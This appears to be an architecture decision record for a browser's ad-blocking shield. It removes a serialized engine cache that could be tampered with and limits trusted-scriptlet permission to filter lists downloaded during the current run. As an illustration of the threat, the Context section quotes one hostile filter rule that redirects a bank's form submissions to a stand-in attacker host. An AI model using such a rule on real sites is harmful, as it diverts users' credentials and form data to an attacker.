# 0083. Filter lists: no engine cache, trusted scriptlets only from lists downloaded in the run

Status: Proposed (security-sensitive: needs review by both maintainers)
Date: 2026-12-09

Supersedes the engine cache of ADR 0011 (its `engine.dat` bullet) and narrows which
rules may use trusted scriptlets under ADR 0054.

## Context

The threat model treats the profile as writable by any program of the user
(`docs/security/threat-model.md`, "Infostealer resident as the user"): stored scriptlet
code is checked by hash each time it is read, and the browser process is non-dumpable so
such a program cannot read unlocked keyrings from its memory. Two files of the shield
crossed that line.

- `filter-lists/engine.dat`, the serialized engine, was loaded at start when
  `engine.json` named the enabled lists. `adblock` 0.13.6 checks only its own version
  and a SeaHash checksum before reading the flatbuffer without verification
  (`Engine::deserialize`; the crate's comment says the checksum "does not stop someone
  who can rewrite the file"). A rewritten file makes the browser process read out of
  bounds in `unsafe` code, in the process that holds unlocked keyrings; and a forged
  engine can carry any rule with any permission.
- The stored lists pass only `lists::validate` (shape and size). The rules of uBlock
  Origin's two lists carry the permission that trusted scriptlets need
  (`trusted-set-attr`, `trusted-set-cookie`, `trusted-replace-xhr-response`...), which
  can rewrite a page's forms and responses. A rule added to the stored copy, such as
  `bank.example##+js(trusted-set-attr, form, action, https://evil.example/c)`, ran in
  that site's main world from the next start, past the vault and the plugin grants.

Measured (`results/shield-compile-2026-12-09`, a loaded machine, so an upper bound):
compiling EasyList and EasyPrivacy takes 130 ms p50 in a release build (572 ms in a debug
build), with uBlock Origin's lists 139 ms, every ad list of the catalog 174 ms; loading
the cache took about 2 ms. Compiling runs on the `filter-lists` worker thread, and
until the engine is installed nothing is blocked, which is what a start without a cache
always did.

The project signs a manifest for scriptlet code, not for lists: lists change daily and
come from third parties, so a signed list manifest would need a signing service that
does not exist.

## Decision

The engine is compiled from the stored lists at every start, never loaded; and a stored
uBlock Origin list's rules get the trusted-scriptlet permission only when the text was
downloaded over HTTPS in this run.

- No engine is saved. At start the worker removes `engine.dat`, `engine.json` and their
  `.tmp` files if an earlier version left them, and warns if it cannot.
- The worker keeps, in memory only, the SHA-256 of each list it downloaded and stored in
  this run. When it compiles, a list that may be trusted (`FilterList::is_trusted`: uBlock
  filters and Quick fixes) is granted the permission only if the copy it read from disk
  has that hash. The scriptlet index handed to renderers is compiled with the same grant.
- While scriptlets are on, such a list that was not downloaded in this run counts as due,
  so a start downloads uBlock Origin's two lists again (two requests to
  `ublockorigin.github.io`, only for users who turned scriptlets on). Until the download
  succeeds, their stored copies compile without the permission: their other rules and
  ordinary scriptlets apply, trusted scriptlets do not. A start without network keeps it
  that way, retried hourly.
- The end-to-end test downloads lists from its fixture server (`--test-filter-lists`,
  refused on the real profile like the other test doubles).

An HMAC over the cache or the lists was not chosen: its key would have to be somewhere a
program running as the user cannot read. The vault is locked at start, and the system
keyring answers that program as it answers the browser.

## Consequences

- A rewritten profile can no longer feed the engine's decoder, and the cost is about
  0.13 to 0.18 s of a worker thread per start in release builds (twice with scriptlets
  on), during which nothing is blocked. If a list set ever takes seconds to compile, or
  pages load unblocked in a way users notice, revisit with an authenticated cache whose
  key the vault releases.
- A program of the user can still change the stored lists: add `@@` exceptions, hide or
  show elements, add ordinary scriptlets (pinned code with the rule's arguments), or turn
  threat lists into junk that passes `validate`. Trusted scriptlets need a download in
  the run, which such a program cannot forge without controlling the network or the
  list's host. The same program can change `settings.json` to turn blocking off, which
  the threat model lists.
- With scriptlets on, trusted scriptlets work from shortly after start, once two lists
  are downloaded; offline they do not work at all. Every start with scriptlets on makes
  two requests the user caused by turning scriptlets on.
